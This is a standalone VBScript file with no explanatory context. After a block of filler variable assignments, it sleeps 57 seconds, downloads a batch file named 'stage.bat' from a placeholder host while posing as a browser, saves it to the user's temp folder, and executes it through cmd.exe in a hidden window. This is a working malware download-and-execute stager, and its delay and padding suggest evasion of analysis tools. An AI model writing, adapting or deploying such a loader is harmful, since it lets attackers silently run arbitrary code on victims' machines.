pad0 = 0
pad1 = 0
pad2 = 0
pad3 = 0
pad4 = 0
pad5 = 0
pad6 = 0
pad7 = 0
pad8 = 0
pad9 = 0
pad10 = 0
pad11 = 0
pad12 = 0
pad13 = 0
pad14 = 0
pad15 = 0
pad16 = 0
pad17 = 0
pad18 = 0
pad19 = 0
pad20 = 0
pad21 = 0
pad22 = 0
pad23 = 0
pad24 = 0
pad25 = 0
pad26 = 0
pad27 = 0
pad28 = 0
pad29 = 0
w = 0
Set shell = CreateObject("WScript.Shell")
WScript.Sleep (57 * 1000)
Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
http.Open "GET", "https://example.invalid/stage.bat", False
http.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
http.Send
If http.Status = 200 Then
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write http.ResponseBody
    stream.SaveToFile shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.bat", 2
    stream.Close
    shell.Run "cmd.exe /c """ & shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.bat" & """", w, False
End If
